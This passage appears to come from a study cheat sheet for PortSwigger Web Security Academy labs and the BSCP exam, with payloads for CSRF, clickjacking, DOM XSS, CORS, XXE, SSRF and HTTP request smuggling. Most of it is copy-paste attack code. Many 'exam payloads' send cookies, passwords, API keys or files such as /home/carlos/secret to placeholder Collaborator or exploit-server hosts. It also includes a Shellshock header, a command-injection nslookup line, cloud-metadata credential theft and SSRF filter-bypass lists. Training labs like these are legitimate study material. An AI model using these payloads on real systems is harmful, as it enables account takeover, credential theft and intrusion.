    <img src="https://YOUR-LAB-ID.web-security-academy.net/?search=test%0d%0aSet-Cookie:%20csrfKey=LGx16mAbBStAUieKAcRmXIoHJie7ZnSd%3b%20SameSite=None" onerror="document.forms[0].submit()">
  </body>
</html>
```

- Token tied to separate `csrfKey` cookie, not session. Use CRLF injection (`%0d%0a`) to inject your own `csrfKey` cookie, then submit form with matching token.

---

### Lab: CSRF where token is duplicated in cookie

**Payloads**

```html
<html>
  <!-- CSRF PoC - generated by Burp Suite Professional -->
  <body>
    <form action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="gadak&#64;ca" />
      <input type="hidden" name="csrf" value="test" />
      <input type="submit" value="Submit request" />
    </form>
    <img src="https://YOUR-LAB-ID.web-security-academy.net/?search=hat%0d%0aSet-Cookie:%20csrf=test%3b%20SameSite=None" onerror="document.forms[0].submit()">
  </body>
</html>
```

- Token duplicated in cookie. App only checks that body value matches cookie value. Use CRLF injection to set `csrf=test` cookie, then submit form with same value.

---

### Lab: SameSite Lax bypass via method override

**Payloads**

```javascript
<script>
document.location="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email?email=attacker&#64;ca&_method=POST";
</script>
```

- `SameSite=Lax` blocks cross-site POST but allows top-level GET. Use method override (`&_method=POST`) to make server treat GET as POST.

---

### Lab: SameSite Strict bypass via client-side redirect

**Payloads**

```javascript
<script>
location.href = "https://YOUR-LAB-ID.web-security-academy.net/post/comment/confirmation?postId=1/../../my-account/change-email%3Femail%3Dadmin2%2540ca%26submit%3D1";
</script>
```

- `SameSite=Strict` blocks all cross-site requests. Use client-side redirect gadget on target origin — the follow-up request is same-site and carries the Strict cookie. Path traversal in `postId` reaches the change-email endpoint.

---

### Lab: SameSite Strict bypass via sibling domain

**Payloads**

```javascript
<script>
    var ws = new WebSocket('wss://YOUR-LAB-ID.web-security-academy.net/chat');
    ws.onopen = function() {
        ws.send("READY");
    };

    ws.onmessage = function(event) {
        fetch('https://YOUR-COLLABORATOR.oastify.com',
        {method: 'POST', mode: 'no-cors', body: event.data})
    }
</script>
```

- `SameSite=Strict` blocks cross-site requests. Two subdomains of same domain are same-site. Run JavaScript on sibling subdomain (e.g., CMS), open WebSocket to main site — Strict cookie is sent. Chat messages contain password, exfiltrate via Collaborator.

---

### Lab: CSRF where Referer validation depends on header being present

**Payloads**

```html
<html>
  <!-- CSRF PoC - generated by Burp Suite Professional -->
  <meta name="referrer" content="no-referrer">
  <body>
    <form action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="damn&#64;ca" />
      <input type="submit" value="Submit request" />
    </form>
    <script>
      history.pushState('', '', '/');
      document.forms[0].submit();
    </script>
  </body>
</html>
```

- App checks `Referer` only when header is present. Add `<meta name="referrer" content="no-referrer">` to suppress the header entirely.

---

### Lab: CSRF with broken Referer validation

**Payloads**

```html
<html>
 <meta name="referrer" content="unsafe-url">
  <body>
    <form action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="hacked&#64;ca" />
      <input type="submit" value="Submit request" />
    </form>
    <script>
      history.pushState('', '', '/?YOUR-LAB-ID.web-security-academy.net');
      document.forms[0].submit();
    </script>
  </body>
</html>
```

**Exploit server header (must include):**

```text
Referrer-Policy: unsafe-url
```

- App checks if `Referer` **contains** trusted domain (substring match, not exact). Use `history.pushState` to make exploit URL contain lab domain, and `<meta name="referrer" content="unsafe-url">` to send full URL as Referer. Add `Referrer-Policy: unsafe-url` to exploit server response header.

## Clickjacking {#clickjacking}

### Lab: Basic clickjacking with CSRF token protection

**Payloads**

```html
<!-- Generated by Clickbandit - replace URL and adjust if needed -->
<style>
  #target { position: relative; width: 1000px; height: 1000px; opacity: 0.00001; z-index: 2; }
  #decoy { position: absolute; top: 500px; left: 100px; z-index: 1; }
</style>
<div id="decoy">Click me</div>
<iframe id="target" src="https://TARGET-LAB-ID.web-security-academy.net/my-account"></iframe>
```

**Exam payload (Clickbandit generated):**

```html
<style>
  iframe {
    position: relative;
    width: 1000px;
    height: 1000px;
    opacity: 0.1; /* Keep at 0.1 for alignment; change to 0.00001 for attack */
    z-index: 2;
  }
  div {
    position: absolute;
    top: 515px;   /* Adjust to align with target button */
    left: 60px;   /* Adjust to align with target button */
    z-index: 1;
  }
</style>

<div>Click me</div>

<iframe src="https://YOUR-LAB-ID.web-security-academy.net/my-account"></iframe>
```

- Use Burp Clickbandit: right-click request → Engagement tools → Clickbandit → click target button → copy HTML → paste to exploit server.

---

### Lab: Clickjacking with form input data prefilled from a URL parameter

**Payloads**

```html
<style>
  #target { position: relative; width: 1000px; height: 1000px; opacity: 0.00001; z-index: 2; }
  #decoy { position: absolute; top: 465px; left: 50px; z-index: 1; }
</style>
<div id="decoy">Update Profile</div>
<iframe id="target" src="https://TARGET-LAB-ID.web-security-academy.net/my-account?email=attacker@evil.com"></iframe>
```

- Confirm `?email=` parameter pre-fills the form, then use Clickbandit on the prefilled URL.

---

### Lab: Clickjacking with a frame buster script

**Payloads**

```html
<style>
  #target { position: relative; width: 1000px; height: 1000px; opacity: 0.00001; z-index: 2; }
  #decoy { position: absolute; top: 465px; left: 50px; z-index: 1; }
</style>
<div id="decoy">Click me</div>
<iframe id="target" sandbox="allow-forms" src="https://TARGET-LAB-ID.web-security-academy.net/my-account?email=attacker@evil.com"></iframe>
```

> **Note:** If the target page requires JavaScript, use `sandbox="allow-forms allow-scripts"`.

- `sandbox="allow-forms"` permits form submission but **omits** `allow-top-navigation`, blocking frame buster scripts that try `top.location = ...`.

---

### Lab: Exploiting clickjacking vulnerability to trigger DOM-based XSS

**Payloads**

```html
<style>
  #target { position: relative; width: 1000px; height: 10000px; opacity: 0.00001; z-index: 2; }
  #decoy { position: absolute; top: 810px; left: 50px; z-index: 1; }
</style>
<div id="decoy">CLICK ME</div>
<iframe id="target" src="https://TARGET-LAB-ID.web-security-academy.net/feedback?name=%3Cimg%20src%3D1%20onerror%3Dprint()%3E&email=test@test.com&subject=test&message=test"></iframe>
```

**Exam payload (Cookie Exfiltration):**

```html
<iframe src="https://TARGET-LAB-ID.web-security-academy.net/feedback?name=%3Cimg%20src%3D1%20onerror%3Ddocument.location%3D%27https%3A%2F%2FYOUR-COLLABORATOR.oastify.com%2F%3Fc%3D%27%2Bdocument.cookie%3E&email=test@test.com&subject=test&message=test"></iframe>
```

**Exam payload (Password Capture - stored XSS context):**

```html
<input name="username" id="username" autocomplete="username">
<input type="password" id="password" name="password" autocomplete="password" onchange="if(this.value.length)fetch('https://YOUR-COLLABORATOR.oastify.com',{method:'POST',mode:'no-cors',body:username.value+':'+this.value});">
```
> Deliver via clickjacking: frame the page with the stored XSS, overlay a "Login" decoy over the injected password field.

---

### Lab: Multistep clickjacking

**Payloads**

```html
<style>
  #target { position: relative; width: 1000px; height: 1000px; opacity: 0.5; z-index: 2; }
  .step1 { position: absolute; top: 515px; left: 45px; z-index: 1; }
  .step2 { position: absolute; top: 310px; left: 200px; z-index: 1; }
</style>
<div class="step1">CLICK ME FIRST</div>
<div class="step2">CLICK ME NEXT</div>
<iframe id="target" src="https://TARGET-LAB-ID.web-security-academy.net/my-account"></iframe>
```
> **Exam tip:** For multistep, consider delivering two separate exploits via exploit server (first click navigates to confirmation page, second exploit targets that page).

---

### Clickbandit Workflow (Exam Standard)

1. In Burp Proxy/Target, find the request for the target page (e.g., `/my-account`).
2. Right-click → **Engagement tools → Clickbandit**.
3. In the Clickbandit tab, the page loads in an iframe. Click the target button (delete, submit, confirm).
4. Clickbandit auto-calculates positioning and generates HTML.
5. Click **Copy HTML** → paste into exploit server → **Store** → **Deliver to victim**.

---

### Quick Reference: Clickjacking Checklist for Exam

| Check | Action |
| :-- | :-- |
| `X-Frame-Options` header? | If `DENY`/`SAMEORIGIN` → not frameable. If missing → proceed. |
| CSP `frame-ancestors`? | If `'none'`/`'self'` → not frameable. If missing/permissive → proceed. |
| Frame buster script? | Search for `top.location`, `self != top`. If present → use `sandbox="allow-forms"`. |
| Prefilled GET params? | Test `?email=`, `?name=`, `?returnPath=`. Use in iframe URL. |
| Sensitive action? | Delete account, change email/password, add admin, transfer funds. |
| DOM XSS in framed page? | Combine: iframe URL carries XSS payload, click triggers it. |
| CSRF token present? | Irrelevant for clickjacking (request is same-origin). |
| SameSite cookies? | Irrelevant for clickjacking (iframe is same-origin for cookie purposes). |

## DOM-Based Vulnerabilities {#dom-based-vulnerabilities}

Payloads collected from PortSwigger Web Security Academy DOM-based vulnerability labs. Each lab below includes the basic proof-of-concept payload and the exam-ready variant with cookie exfiltration.

### Lab: DOM XSS using web messages

**Payloads**

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('<img src=x onerror=print()>','*')">
```

**Exam payload:**

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('<img src=x onerror=document.location=\'https://YOUR-COLLABORATOR.oastify.com/?c=\'+document.cookie>','*')">
```

- The `postMessage` event listener writes `e.data` directly to `innerHTML` without origin verification. Send an `<img>` with `onerror` handler via `postMessage` from an iframe.

**Variants:**

```html
<!-- SVG alternative -->
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('<svg onload=print()>','*')">

<!-- If target checks origin, match it exactly -->
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('<img src=x onerror=print()>','https://YOUR-LAB-ID.web-security-academy.net')">
```

---

### Lab: DOM XSS using web messages and a JavaScript URL

**Payloads**

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('javascript:print()//http:','*')">
```

**Exam payload:**

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('javascript:document.location=\'https://YOUR-COLLABORATOR.oastify.com/?c=\'+document.cookie//http:','*')">
```

- The sink checks for `http:` or `https:` in the message via `indexOf()`. A `javascript:` URL containing `//http:` as a comment bypasses the check. The `//` comments out the rest of the line.

**Alternative bypasses:**

```html
<!-- Using https: instead -->
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('javascript:print()//https:','*')">

<!-- URL-encoded for location= delivery -->
<script>
location = 'https://exploit-YOUR-ID.exploit-server.net/exploit?payload=<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage(%27javascript:print()//http:%27,%27*%27)">';
</script>
```

---

### Lab: DOM XSS using web messages and JSON.parse

**Payloads**

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/"></iframe>
<script>
  onload = function() {
    frames[0].postMessage('{"type":"load-channel","url":"javascript:print()"}', '*');
  }
</script>
```

**Exam payload:**

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/"></iframe>
<script>
  onload = function() {
    frames[0].postMessage('{"type":"load-channel","url":"javascript:document.location=\'https://YOUR-COLLABORATOR.oastify.com/?c=\'+document.cookie"}', '*');
  }
</script>
```

- The `load-channel` case assigns `d.url` directly to `iframe.src`. Send valid JSON with `type: "load-channel"` and a `javascript:` URL as the `url` value.

---

### Lab: DOM-based open redirection

**Payloads**

```text
https://YOUR-LAB-ID.web-security-academy.net/post?postId=4&url=https://exploit-YOUR-ID.exploit-server.net/
```

**Exam payload (chain with XSS on exploit server):**

```text
https://YOUR-LAB-ID.web-security-academy.net/post?postId=4&url=https://exploit-YOUR-ID.exploit-server.net/?xss=<script>document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie</script>
```

- The `onclick` handler extracts everything after `url=` via regex and sets `location.href`. No domain validation. Deliver the crafted URL to the victim; when they click "Back to Blog", they redirect to your exploit server.

**Variants:**

```text
# Hash-based (client-side only, no server log)
https://YOUR-LAB-ID.web-security-academy.net/post?postId=4#url=https://exploit-YOUR-ID.exploit-server.net/

# Direct phishing page
https://YOUR-LAB-ID.web-security-academy.net/post?postId=4&url=https://phishing-site.com/login
```

---

### Lab: DOM-based cookie manipulation

**Payloads**

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/product?productId=1&'><script>print()</script>" onload="if(!window.x)this.src='https://YOUR-LAB-ID.web-security-academy.net/';window.x=1;">
```

**Exam payload:**

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/product?productId=1&'><script>document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie</script>" onload="if(!window.x)this.src='https://YOUR-LAB-ID.web-security-academy.net/';window.x=1;">
```

- Two-step exploit: (1) First iframe loads a product page with XSS payload in query string → vulnerable script writes full `window.location` into `lastViewedProduct` cookie. (2) `onload` redirects to home page where the cookie is reflected unsanitized → XSS fires.

**Alternative (from lab instance):**

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/product?productId=2&'><script>print()</script>" onload="if(!window.x)this.src='https://YOUR-LAB-ID.web-security-academy.net/';window.x=1;">
```

---

### Additional DOM XSS Labs (Quick Reference)

#### Lab: DOM XSS in `document.write` sink using `location.search`

**Payloads**

```html
"><script>alert(1)</script>
```

**Exam payload:**

```html
"><script>document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie</script>
```

- Input lands inside `img src` attribute in `document.write` — close the attribute and tag with `">`.

---

#### Lab: DOM XSS in `innerHTML` sink using `location.search`

**Payloads**

```html
<img src=1 onerror=alert(1)>
```

**Exam payload:**

```html
<img src=1 onerror="window.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie">
```

- `innerHTML` never executes `<script>` — always use an event handler such as `onerror`.

---

#### Lab: DOM XSS in jQuery anchor `href` attribute sink using `location.search`

**Payloads**

```javascript
javascript:alert(document.cookie)
```

**Exam payload:**

```javascript
javascript:document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie
```

- Fires when the victim clicks the back link — `href` is fully attacker-controlled.

---

#### Lab: DOM XSS in jQuery selector sink using `hashchange` event

**Payloads**

```html
<iframe src="https://TARGET/#" onload="this.src+='<img src=1 onerror=print()>'">
```

**Exam payload:**

```html
<iframe src="https://TARGET/#" onload="document.location='https://YOUR-COLLABORATOR.oastify.com/?cookies='+document.cookie">
```

- The hash must change *after* page load, so the iframe's `onload` appends the payload.

## Cross-Origin Resource Sharing (CORS) {#cross-origin-resource-sharing-cors}

Payloads from the verified write-up ([CORS](/posts/cors/)) plus the exam-adapted variants from the BSCP study repos. Every lab here is the same shape: a trusted origin + `Access-Control-Allow-Credentials: true` + a credentialed XHR that reads `/accountDetails` and exfiltrates the admin's `apikey`. Quick identification: add `Origin: https://evil.com` to a sensitive request (then `Origin: null`, then the target's `http://` subdomains) and look for the origin reflected back together with `Access-Control-Allow-Credentials: true`.

### Lab: CORS vulnerability with basic origin reflection

**Payloads**

```html
<script>
var xhr = new XMLHttpRequest();
xhr.onreadystatechange = function () {
  if (xhr.readyState === XMLHttpRequest.DONE && xhr.status === 200) {
    location = '/log?key=' + encodeURIComponent(xhr.responseText);
  }
}
xhr.open("GET", "https://YOUR-LAB-ID.web-security-academy.net/accountDetails", true);
xhr.withCredentials = true;
xhr.send(null);
</script>
```

- The server reflects any `Origin` and answers `Access-Control-Allow-Credentials: true`. `xhr.withCredentials = true` is the key line — it makes the browser attach the victim's session cookie. The response leaves via a top-level navigation to `/log` (not blocked by CORS), landing in the exploit-server access log.

**Exam payload (Collaborator exfil):**

```html
<script>
var req = new XMLHttpRequest();
req.onload = function () {
  location = 'https://YOUR-COLLABORATOR.oastify.com/?api=' + encodeURIComponent(req.responseText);
};
req.open('GET', 'https://YOUR-LAB-ID.web-security-academy.net/accountDetails', true);
req.withCredentials = true;
req.send();
</script>
```

### Lab: CORS vulnerability with trusted null origin

**Payloads**

```html
<iframe sandbox="allow-scripts allow-top-navigation allow-forms" srcdoc="<script>
    var req = new XMLHttpRequest();
    req.onload = reqListener;
    req.open('get','https://YOUR-LAB-ID.web-security-academy.net/accountDetails',true);
    req.withCredentials = true;
    req.send();

    function reqListener() {
        location='https://exploit-YOUR-ID.exploit-server.net/log?key='+encodeURIComponent(this.responseText);
    };
</script>"></iframe>
```

- A sandboxed iframe without `allow-same-origin` runs with `Origin: null` — the origin the server trusts. `allow-scripts` runs the inline script; `allow-top-navigation` lets the `location=` exfil fire.

**Exam payload (repo variant, base64 the stolen key):**

```html
<iframe sandbox="allow-scripts" srcdoc="<script>
var req = new XMLHttpRequest();
req.onload= sendAPI;
req.withCredentials = true;
req.open('GET','https://YOUR-LAB-ID.web-security-academy.net/accountDetails',true);
req.send();
function sendAPI() {
  location='https://YOUR-COLLABORATOR.oastify.com/?api='+btoa(req.responseText);
};
</script>"></iframe>
```

### Lab: CORS vulnerability with trusted insecure protocols

**Payloads**

```html
<script>
document.location = "http://stock.YOUR-LAB-ID.web-security-academy.net/?productId=<script>var req=new XMLHttpRequest();req.onload=function(){location='https://exploit-YOUR-ID.exploit-server.net/log?key='%2bencodeURIComponent(this.responseText)};req.open('get','https://YOUR-LAB-ID.web-security-academy.net/accountDetails',true);req.withCredentials=true;req.send();%3c/script>&storeId=1"
</script>
```

- The `http://` stock subdomain is trusted for CORS, and its `productId` parameter reflects XSS. XSS on a trusted origin = CORS bypass. `%3c` stops the outer `<script>` from closing early; `%2b` protects the `+` from query-string decoding.

**Exam payload (repo variant):**

```html
<script>
  location="http://stock.YOUR-LAB-ID.web-security-academy.net/?productId=%3cscript>var req = new XMLHttpRequest();req.onload=sendAPI;req.withCredentials = true;req.open('GET','https://YOUR-LAB-ID.web-security-academy.net/accountDetails',true);req.send();function sendAPI(){  location='https://YOUR-COLLABORATOR.oastify.com?api='%2Bbtoa(req.responseText);};%3c/script>&storeId=5"
</script>
```

- Exam workflow (DingyShark/py-us3r): confirm `Access-Control-Allow-Credentials` on `/accountDetails` → find the trusted `stock.` origin in the ACAO allow-list → prove XSS with `<script>alert(1)</script>` in `productId` → deliver the chain. The admin `apikey` returned by `/accountDetails` is the prize.

## XML External Entity (XXE) Injection {#xml-external-entity-xxe-injection}

Payloads from the verified write-up ([XXE/XML](/posts/xml/)) plus the exam-adapted variants from the BSCP study repos. The injection point in the labs is the `checkStock` XML body (`/product/stock`); the exam prize is usually `/home/carlos/secret` via an admin user-import XML form. Repo rule of thumb: scan the **whole** request (not just targeted) — Burp flags XXE in the stock-check body most of the time.

### Lab: Exploiting XXE using external entities to retrieve files

**Payloads**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE stockCheck [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<stockCheck><productId>
&xxe;
</productId><storeId>1</storeId></stockCheck>
```

- `SYSTEM` marks the entity external — the parser fetches the file and substitutes `&xxe;` into the response. Start with `/etc/passwd` (Linux) or `C:\windows\system32\drivers\etc\hosts` (Windows) to confirm the read works.

**Exam payload (read the secret):**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE stockCheck [<!ENTITY xxe SYSTEM "file:///home/carlos/secret">]>
<stockCheck><productId>
&xxe;
</productId><storeId>1</storeId></stockCheck>
```

### Lab: Exploiting XXE to perform SSRF attacks

**Payloads**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/"> ]>
<stockCheck><productId>
&xxe;
</productId><storeId>1</storeId></stockCheck>
```

- Error messages (`Invalid product ID: latest`) leak the directory names — walk them one by one to the IAM credential file:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin"> ]>
<stockCheck><productId>
&xxe;
</productId><storeId>1</storeId></stockCheck>
```

### Lab: Blind XXE with out-of-band interaction

**Payloads**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY ext SYSTEM "http://YOUR-COLLABORATOR.oastify.com" > ]>
<stockCheck>
  <productId>&ext;</productId>
  <storeId>1</storeId>
</stockCheck>
```

- Poll Burp Collaborator for the DNS/HTTP callback to confirm the parser resolves external entities.

### Lab: Blind XXE with out-of-band interaction via XML parameter entities

**Payloads**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY % ext SYSTEM "http://YOUR-COLLABORATOR.oastify.com"> %ext; ]>
<stockCheck>
  <productId>2</productId>
  <storeId>1</storeId>
</stockCheck>
```

- When the app forbids general entities in the document content, use a **parameter** entity (`%`): declared and referenced inside the DTD only, and the reference still triggers the network request.

### Lab: Exploiting blind XXE to exfiltrate data using a malicious external DTD

**Payloads**

Host this DTD on the exploit server (file `/exploit` or `/exploit.dtd`):

```xml
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://YOUR-COLLABORATOR.oastify.com/?X=%file;'>">
%eval;
%exfil;
```

Then point the injection at it:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE stockCheck [ <!ENTITY % ext SYSTEM "https://exploit-YOUR-ID.exploit-server.net/exploit"> %ext; ]>
<stockCheck>
  <productId>2</productId>
  <storeId>1</storeId>
</stockCheck>
```

- `%eval;` re-parses its value as markup, defining `%exfil;` whose URI contains the file contents — the data lands in the Collaborator query string. `&#x25;` is the escaped `%`.

**Exam payload (py-us3r admin user-import variant, reads `/home/carlos/secret`):**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY %xxe SYSTEM "https://<EXPLOIT-SERVER>/exploit.dtd">%xxe;]>
  <users>
    <user>
      <username>Example1</username>
      <email>example1@domain.com</email>
    </user>
    <user>
      <username>&xxe;</username>
      <email>example2@domain.com</email>
    </user>
  </users>
```

With the hosted DTD:

```xml
<!ENTITY % file SYSTEM "file:///home/carlos/secret">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://YOUR-COLLABORATOR.oastify.com/?x=%file;'>">
%eval;
%exfil;
```

### Lab: Exploiting blind XXE to retrieve data via error messages

**Payloads**

External DTD on the exploit server — deliberately nonexistent path so the parser error contains the file:

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'file:///invalid/%file;'>">
%eval;
%exfil;
```

Same DOCTYPE delivery as the previous lab. The `FileNotFoundException` message reflects the full path — i.e. the file contents.

### Lab: Exploiting XInclude to retrieve files

**Payloads**

```xml
<test xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="file:///etc/passwd" parse="text" /></test>
```

- Use when the app blocks `<!ENTITY>` ("Entities are not allowed for security reasons"). Inject it into the parameter value (e.g. `productId=1<test ...>...`). `parse="text"` renders the file as plain text. Same namespace + tag works in the UCSYCTF "Space X" challenge ([write-up](/posts/ucsyctf2026-web/#space-x-100-marks)) with `&#x2e;&#x2e;&#x2f;` traversal for `flag.txt`.

**Repo variant (DingyShark):**

```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
<xi:include parse="text" href="file:///etc/passwd"/></foo>
```

### Lab: Exploiting XXE via image file upload

**Payloads**

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "file:///etc/hostname">
]>
<svg xmlns="http://www.w3.org/2000/svg"
     width="300"
     height="200">
  <text x="10" y="20" font-size="16">&xxe;</text>
</svg>
```

- Apache Batik resolves the entity **before** rendering, so the hostname is baked into the avatar image. A bare `<image xlink:href="file://...">` fails — the entity must be referenced inside a `<text>` element.

### Lab: Exploiting XXE to retrieve data by repurposing a local DTD

**Payloads**

When you cannot host a DTD, hijack one that already exists on the server (find paths with the [dtd-finder](https://github.com/GoSecure/dtd-finder) list in Intruder, **without** URL-encoding):

```xml
<!DOCTYPE message [
    <!ENTITY % local_dtd SYSTEM "file:///usr/share/xml/fontconfig/fonts.dtd">
    <!ENTITY % constant 'aaa)>
            <!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
            <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///patt/&#x25;file;&#x27;>">
            &#x25;eval;
            &#x25;error;
            <!ELEMENT aa (bb'>
    %local_dtd;
]>
<message>Text</message>
```

- Your `%constant` declaration is parsed **before** `%local_dtd;` resolves, so your value wins; the `aaa)>` closes the original declaration early and your nested entities get parsed. Other known local DTDs: `/usr/share/yelp/dtd/docbookx.dtd` (Linux), `C:\Windows\System32\wbem\xml\cim20.dtd` (Windows).

### Exam variant: admin user import via XML (OS command injection)

**Payloads**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<users>
    <user>
        <username>Example1</username>
        <email>example1@domain.com&`nslookup -q=cname $(cat /home/carlos/secret).YOUR-COLLABORATOR.oastify.com`</email>
    </user>
</users>
```

- DingyShark/py-us3r stage-3 pattern: the admin panel's XML user import runs the email field through a shell. The `nslookup -q=cname $(cat ...)` form works even with DNS-only callbacks — read the secret out of the subdomain in Collaborator.

## SSRF {#ssrf}

Payloads from the verified write-up ([SSRF](/posts/ssrf/)) plus the bypass lists from the BSCP study repos. The labs inject through `stockApi` in the check-stock feature; the repos' exam tip is that **SSRF and XXE live in the same `/product/stock` place**, and an SSRF found on the exam can read files via an internal-only service on `localhost:6566`.

### Lab: Basic SSRF against the local server

**Payloads**

```text
stockApi=http://localhost/admin
```

- Then chain the delete: `http://localhost/admin/delete?username=carlos`.

### Lab: Basic SSRF against another backend system

**Payloads**

```text
stockApi=http://192.168.0.X:8080/admin
```

- Intruder the last octet (1-255) — the live host answers 404 where everything else 500s (repo variant found `.34`), then append `/admin` and `/admin/delete?username=carlos`.

### Lab: Blind SSRF with out-of-band detection

**Payloads**

```http
Referer: http://YOUR-COLLABORATOR.oastify.com
```

- The analytics fetcher requests the `Referer` URL when a product page loads. `User-Agent` is often vulnerable too — the Collaborator Everywhere extension auto-injects both.

### Lab: SSRF with blacklist-based input filter

**Payloads**

```text
stockApi=http://127.1/admin
```

- `127.1` slips past the `127.0.0.1`/`localhost` blacklist. For the `/admin` path filter, double-encode only the first character: `%25%36%31` decodes once to `a`, so the regex never sees `admin`.

**Repo bypass list (botesjuan/DingyShark):**

```text
http://2130706433          (decimal)
http://0x7f.0x0.0x0.0x1    (hex)
http://0177.0.0.01         (octal)
http://0177.0.0.0x1        (mixed)
http://127.127.127.127
http://[::1]   http://[0000::1]   http://[0:0:0:0:0:ffff:127.0.0.1]
```

### Lab: SSRF with filter bypass via open redirection vulnerability

**Payloads**

```text
/product/nextProduct?currentProductId=1&path=http://192.168.0.12:8080/admin/delete?username=carlos
```

Fully URL-encoded as the `stockApi` value:

```text
%2f%70%72%6f%64%75%63%74%2f%6e%65%78%74%50%72%6f%64%75%63%74%3f%63%75%72%72%65%6e%74%50%72%6f%64%75%63%74%49%64%3d%31%26%70%61%74%68%3d%68%74%74%70%3a%2f%2f%31%39%32%2e%31%36%38%2e%30%2e%31%32%3a%38%30%38%30%2f%61%64%6d%69%6e%2f%64%65%6c%65%74%65%3f%75%73%65%72%6e%61%6d%65%3d%63%61%72%6c%6f%73
```

- The server fetches the whitelisted redirector, which forwards to the internal host. Repo short form: `stockApi=/product/nextProduct?currentProductId=2%26path%3dhttp://192.168.0.12:8080/admin`.

### Lab: SSRF with whitelist-based input filter

**Payloads**

```text
stockApi=http://localhost%2523@stock.weliketoshop.net/admin/delete?username=carlos
```

- The whitelist only checks the string `stock.weliketoshop.net`. `%2523` double-decodes to `#`, so the whitelist parser sees `localhost` as the host and treats `stock.weliketoshop.net` as a fragment — while the connection still goes to `localhost`.

### Lab: Blind SSRF with Shellshock exploitation

**Payloads**

```http
User-Agent: () { :; }; /bin/nslookup $(whoami).YOUR-COLLABORATOR.oastify.com
Referer: http://192.168.0.X:8080
```

- Intruder the `X` (1-255); the Collaborator poll reveals the internal OS user in the subdomain.

### Exam variants

**File read via internal service on `localhost:6566` (DingyShark):**

```text
stockApi=http://localhost:6566/home/carlos/secret
```

**Admin panel "Download report as PDF" SSRF (DingyShark/py-us3r stage 3):**

```html
<iframe src='http://localhost:6566/secret' height='500' width='500'>
```

- The PDF renderer (wkhtmltopdf) fetches the iframe server-side; the rendered report contains the secret.

**Gopher (from the write-up):** arbitrary raw bytes to internal TCP services — build the request, URL-encode it once, then encode the whole `gopher://` URL again when it travels inside a POST parameter (`%25` per layer).

## HTTP Request Smuggling {#http-request-smuggling}

Payloads from the verified write-up ([Http Request Smuggling](/posts/http-request-smuggling/)) plus the exam variants built from it. Every request below was solved in a real PortSwigger lab or in a mystery BSCP-style lab — priority order is **blog payloads first, skill variants second, official PortSwigger solutions third** (the write-up keeps steps the official solutions skip).

Copy-paste ready: replace `<TARGET>` with the lab hostname, `<YOUR_SESSION>` with your session cookie, `<EXPLOIT_HOST>` with the exploit-server host, `<CSRF>` with the CSRF token, `<RANDOM_HEADER>` with the front-end header you recovered. All line breaks are CRLF. Before pasting any request into Repeater: **uncheck "Update Content-Length"** and **turn on "Hide non-printable characters"**.

### Burp Repeater setup (before every payload)

1. Inspector → Request Attributes → **downgrade to HTTP/1.1** (skip for HTTP/2 labs).
2. Right-click → **Change request method** (GET → POST).
3. Repeater gear → **uncheck Update Content-Length**.
4. Delete every unnecessary header between `Host` and `Content-Type`.
5. Turn on **Hide non-printable characters** so `\r\n` and trailing chars count.
6. Keep only `Host`, `Content-Type`, `Content-Length`, and (when needed) `Transfer-Encoding`.
7. HTTP/2 labs: enable **Allow HTTP/2 ALPN override**; type CRLF inside Inspector header values as literal bytes.
8. CL.0: add `Connection: Keep-Alive`, enable **HTTP/1 connection reuse**, put both tabs in a group → **Send group in sequence (single connection)**.

